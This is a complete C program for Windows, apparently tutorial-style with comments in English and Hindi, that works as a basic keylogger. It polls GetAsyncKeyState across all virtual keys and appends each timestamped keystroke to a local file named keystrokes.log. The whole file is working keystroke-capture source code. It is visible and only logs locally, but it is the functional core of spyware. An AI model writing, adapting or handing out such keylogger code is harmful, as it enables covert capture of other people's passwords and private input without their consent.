#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <windows.h>

// Function to get current timestamp
// समय की जानकारी प्राप्त करने के लिए फंक्शन
void get_timestamp(char* buffer, int size) {
    time_t now = time(0);
    struct tm* timeinfo = localtime(&now);
    strftime(buffer, size, "%Y-%m-%d %H:%M:%S", timeinfo);
}

// Function to log keystrokes to file
// कीस्ट्रोक्स को फाइल में लॉग करने के लिए फंक्शन
void log_keystroke(char key, FILE* log_file) {
    char timestamp[50];
    get_timestamp(timestamp, sizeof(timestamp));
    
    // Log the keystroke with timestamp
    // समय के साथ कीस्ट्रोक को लॉग करना
    fprintf(log_file, "[%s] Key pressed: %c (ASCII: %d)\n", timestamp, key, (int)key);
    fflush(log_file); // Ensure data is written immediately
}

// Function to convert virtual key code to character
// वर्चुअल की कोड को कैरेक्टर में बदलने के लिए फंक्शन
char get_char_from_vk(int vk_code) {
    // Check for special keys first
    // पहले विशेष कीज की जांच करना
    switch(vk_code) {
        case VK_SPACE: return ' ';
        case VK_RETURN: return '\n';
        case VK_TAB: return '\t';
        case VK_BACK: return '\b';
        case VK_CAPITAL: return 1; // CAPS
        case VK_SHIFT: return 2;   // SHIFT
        case VK_CONTROL: return 3; // CTRL
        case VK_MENU: return 4;    // ALT
        case VK_ESCAPE: return 5;  // ESC
        case VK_F1: return 6;      // F1
        case VK_F2: return 7;      // F2
        case VK_F3: return 8;      // F3
        case VK_F4: return 9;      // F4
        case VK_F5: return 10;     // F5
        case VK_F6: return 11;     // F6
        case VK_F7: return 12;     // F7
        case VK_F8: return 13;     // F8
        case VK_F9: return 14;     // F9
        case VK_F10: return 15;    // F10
        case VK_F11: return 16;    // F11
        case VK_F12: return 17;    // F12
        default:
            // For regular characters
            // सामान्य कैरेक्टर्स के लिए
            if (vk_code >= 'A' && vk_code <= 'Z') {
                return (char)vk_code;
            } else if (vk_code >= '0' && vk_code <= '9') {
                return (char)vk_code;
            }
            return '?'; // Unknown key
    }
}

int main() {
    printf("Basic Keylogger Program Started\n");
    printf("मूल कीलॉगर प्रोग्राम शुरू हुआ\n");
    printf("Press Ctrl+C to stop the program\n");
    printf("प्रोग्राम को रोकने के लिए Ctrl+C दबाएं\n\n");
    
    // Open log file
    // लॉग फाइल खोलना
    FILE* log_file = fopen("keystrokes.log", "a");
    if (log_file == NULL) {
        printf("Error: Could not open log file\n");
        printf("त्रुटि: लॉग फाइल नहीं खोल सकते\n");
        return 1;
    }
    
    // Write program start message
    // प्रोग्राम शुरू होने का संदेश लिखना
    char start_time[50];
    get_timestamp(start_time, sizeof(start_time));
    fprintf(log_file, "\n=== Keylogger Session Started at %s ===\n", start_time);
    fflush(log_file);
    
    printf("Logging keystrokes to 'keystrokes.log' file\n");
    printf("कीस्ट्रोक्स को 'keystrokes.log' फाइल में लॉग कर रहे हैं\n");
    
    // Main loop to capture keystrokes
    // कीस्ट्रोक्स को कैप्चर करने के लिए मुख्य लूप
    while (1) {
        // Check if any key is pressed
        // जांच करना कि कोई की दबाई गई है या नहीं
        for (int i = 8; i <= 255; i++) {
            if (GetAsyncKeyState(i) & 0x8000) {
                char key = get_char_from_vk(i);
                
                // Log the keystroke
                // कीस्ट्रोक को लॉग करना
                log_keystroke(key, log_file);
                
                // Print to console for demonstration
                // प्रदर्शन के लिए कंसोल पर प्रिंट करना
                printf("Key pressed: %c\n", key);
                
                // Small delay to avoid multiple logs for same key
                // एक ही की के लिए कई लॉग से बचने के लिए छोटी देरी
                Sleep(100);
            }
        }
        
        // Small delay to prevent high CPU usage
        // उच्च CPU उपयोग को रोकने के लिए छोटी देरी
        Sleep(10);
    }
    
    // This code will never be reached in normal execution
    // सामान्य निष्पादन में यह कोड कभी नहीं पहुंचेगा
    fclose(log_file);
    return 0;
}